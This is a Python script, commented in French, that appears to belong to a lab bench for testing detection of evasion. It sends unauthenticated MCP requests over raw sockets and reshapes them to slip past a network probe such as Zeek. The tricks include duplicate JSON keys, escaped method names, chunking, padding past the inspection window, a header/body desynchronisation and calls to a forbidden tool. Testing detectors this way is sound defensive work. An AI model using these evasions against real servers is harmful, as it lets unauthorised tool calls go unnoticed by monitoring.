#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Emetteur bas niveau pour le banc d'evasion (M7.4, etendu en mission 7-bis).

Envoie, par socket brut, une requete MCP NON authentifiee a un serveur du lab,
deformee selon une technique d'EVASION. But : voir si la sonde detecte encore
quand un attaquant deforme sa requete. Chaque technique est REELLEMENT envoyee a
un vrai serveur. Aucune cible hors du lab. Bibliotheque standard uniquement.

Trois FAMILLES de requete (7B.2), chacune visant une detection :
- liste  : tools/list                      -> INVENTAIRE_OUTILS_EXPOSE ;
- appel  : tools/call d'un outil interdit  -> OUTIL_NON_AUTORISE (politique),
           qui exige d'extraire le NOM de l'outil ;
- desync : en-tete Mcp-Method: tools/list, corps tools/call (vraie
           desynchronisation) -> DESYNC_EN_TETE_CORPS.
Pour la famille liste (par defaut), les octets envoyes sont EXACTEMENT ceux de
M7.4 : le score A publie reste reproductible.

Usage : python evasion_envoyer.py <hote> <port> <technique> [famille]
"""
import gzip, socket, sys

# Lues dans main() (pas au niveau module, pour rester importable sans arguments).
HOTE = None
PORT = None
TECH = "baseline"

CHEMIN = "/mcp"
CORPS_BASE = b'{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}'
OUTIL_INTERDIT = "outil_interdit"   # absent de outils_autorises (politique)

TECHNIQUES = ["baseline", "gzip-body", "unicode-method", "slash-echappe",
              "dup-method-key", "batch", "chunked", "header-case", "big-body",
              "big-body-params", "h2c-upgrade", "websocket-upgrade"]
FAMILLES = ["liste", "appel", "desync"]


def envoyer_brut(entetes_lignes, corps, raw_override=None):
    """Construit et envoie une requete HTTP/1.1 brute, renvoie la reponse."""
    s = socket.create_connection((HOTE, PORT), timeout=10)
    if raw_override is not None:
        s.sendall(raw_override)
    else:
        tete = ("POST %s HTTP/1.1\r\n" % CHEMIN).encode()
        tete += ("Host: %s:%d\r\n" % (HOTE, PORT)).encode()
        for l in entetes_lignes:
            tete += l.encode() + b"\r\n"
        tete += b"\r\n"
        s.sendall(tete + (corps or b""))
    s.shutdown(socket.SHUT_WR)
    rep = b""
    try:
        while True:
            d = s.recv(4096)
            if not d:
                break
            rep += d
            if len(rep) > 65536:
                break
    except Exception:
        pass
    s.close()
    return rep


def accept_json():
    return ["Content-Type: application/json",
            "Accept: application/json, text/event-stream"]


def corps_famille(famille, methode=None, prefixe=""):
    """Corps JSON-RPC de la famille. methode : valeur JSON BRUTE du champ
    "method" (deja echappee si besoin) ; prefixe : texte insere avant "method"
    (cle dupliquee, bourrage)."""
    if famille == "liste":
        m, params = "tools/list", "{}"
    else:  # appel et desync executent tools/call
        m, params = "tools/call", '{"name":"%s","arguments":{}}' % OUTIL_INTERDIT
    m = methode if methode is not None else m
    return ('{"jsonrpc":"2.0","id":1,%s"method":"%s","params":%s}'
            % (prefixe, m, params)).encode()


def entetes_famille(famille, casse_bizarre=False):
    """En-tetes propres a la famille : la desynchronisation annonce tools/list
    dans Mcp-Method alors que le corps execute tools/call."""
    if famille != "desync":
        return []
    return ["mcp-method:\ttools/list"] if casse_bizarre else ["Mcp-Method: tools/list"]


def main():
    global HOTE, PORT, TECH
    HOTE = sys.argv[1]
    PORT = int(sys.argv[2])
    TECH = sys.argv[3] if len(sys.argv) > 3 else "baseline"
    fam = sys.argv[4] if len(sys.argv) > 4 else "liste"
    if fam not in FAMILLES:
        print("famille inconnue:", fam, file=sys.stderr)
        sys.exit(2)
    base = corps_famille(fam)
    vraie = "tools/list" if fam == "liste" else "tools/call"
    ent = entetes_famille(fam)

    if TECH == "baseline":
        e = accept_json() + ent + ["Content-Length: %d" % len(base)]
        rep = envoyer_brut(e, base)

    elif TECH == "gzip-body":
        corps = gzip.compress(base)
        e = accept_json() + ent + ["Content-Encoding: gzip",
                                   "Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "unicode-method":
        # 8e caractere de la methode echappe en \u00XX (tools/list,
        # tools/call) : JSON valide, meme methode pour le serveur.
        echap = vraie[:7] + "\\u%04x" % ord(vraie[7]) + vraie[8:]
        corps = corps_famille(fam, methode=echap)
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "slash-echappe":
        # "tools\/list" : la barre oblique echappee est du JSON valide
        # (technique ajoutee en mission 7-bis).
        corps = corps_famille(fam, methode=vraie.replace("/", "\\/"))
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "dup-method-key":
        # Deux cles "method" : les parseurs JSON des serveurs gardent la
        # DERNIERE. La premiere est anodine (ping) ; pour la desynchronisation,
        # la premiere RECOPIE l'en-tete (tools/list), si bien qu'une sonde qui
        # lit la premiere cle croit l'en-tete coherent.
        leurre = "tools/list" if fam == "desync" else "ping"
        corps = corps_famille(fam, prefixe='"method":"%s",' % leurre)
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "batch":
        # tableau JSON-RPC (lot) au lieu d'un objet unique
        corps = b"[" + base + b"]"
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "chunked":
        # Transfer-Encoding: chunked, corps decoupe en petits morceaux
        e = accept_json() + ent + ["Transfer-Encoding: chunked"]
        tete = ("POST %s HTTP/1.1\r\nHost: %s:%d\r\n" % (CHEMIN, HOTE, PORT)).encode()
        for l in e:
            tete += l.encode() + b"\r\n"
        tete += b"\r\n"
        morceaux = b""
        pas = 12
        for i in range(0, len(base), pas):
            bloc = base[i:i+pas]
            morceaux += ("%x\r\n" % len(bloc)).encode() + bloc + b"\r\n"
        morceaux += b"0\r\n\r\n"
        rep = envoyer_brut(None, None, raw_override=tete + morceaux)

    elif TECH == "header-case":
        # en-tetes MCP en casse/espacement inhabituels
        e = (["content-type:application/json",
              "ACCEPT:  application/json, text/event-stream",
              "mcp-protocol-version:\t2025-06-18"]
             + entetes_famille(fam, casse_bizarre=True)
             + ["Content-Length: %d" % len(base)])
        rep = envoyer_brut(e, base)

    elif TECH == "big-body":
        # champ de bourrage > 4 Ko AVANT la methode, pour pousser 'method'
        # au-dela de la fenetre de corps de Zeek
        corps = corps_famille(fam, prefixe='"_pad":"%s",' % ("x" * 8192))
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "big-body-params":
        # Variante realiste (7B.2) : le SDK du serveur REJETTE une cle inconnue
        # a la racine (big-body recoit 400 "unrecognized_keys"). On cache donc
        # le bourrage dans params._meta, que le schema accepte, et l'on place
        # "method" APRES params : la methode sort de la fenetre de Zeek.
        extra = ("" if fam == "liste"
                 else ',"name":"%s","arguments":{}' % OUTIL_INTERDIT)
        corps = ('{"jsonrpc":"2.0","id":1,"params":{"_meta":{"pad":"%s"}%s},'
                 '"method":"%s"}' % ("x" * 8192, extra, vraie)).encode()
        e = accept_json() + ent + ["Content-Length: %d" % len(corps)]
        rep = envoyer_brut(e, corps)

    elif TECH == "h2c-upgrade":
        # tentative de bascule HTTP/2 en clair (h2c)
        e = accept_json() + ent + ["Connection: Upgrade, HTTP2-Settings",
                                   "Upgrade: h2c",
                                   "HTTP2-Settings: AAMAAABkAAQAoAAAAAIAAAAA",
                                   "Content-Length: %d" % len(base)]
        rep = envoyer_brut(e, base)

    elif TECH == "websocket-upgrade":
        # tentative de bascule WebSocket (aucun corps MCP envoye)
        e = ["Upgrade: websocket", "Connection: Upgrade",
             "Sec-WebSocket-Key: x3JJHMbDL1EzLkh9GBhXDw==",
             "Sec-WebSocket-Version: 13"]
        rep = envoyer_brut(e, b"")

    else:
        print("technique inconnue:", TECH, file=sys.stderr)
        sys.exit(2)

    ligne = rep.split(b"\r\n", 1)[0].decode("latin1", "replace") if rep else "(pas de reponse)"
    print("[%s/%s] reponse : %s" % (fam, TECH, ligne), file=sys.stderr)


if __name__ == "__main__":
    main()
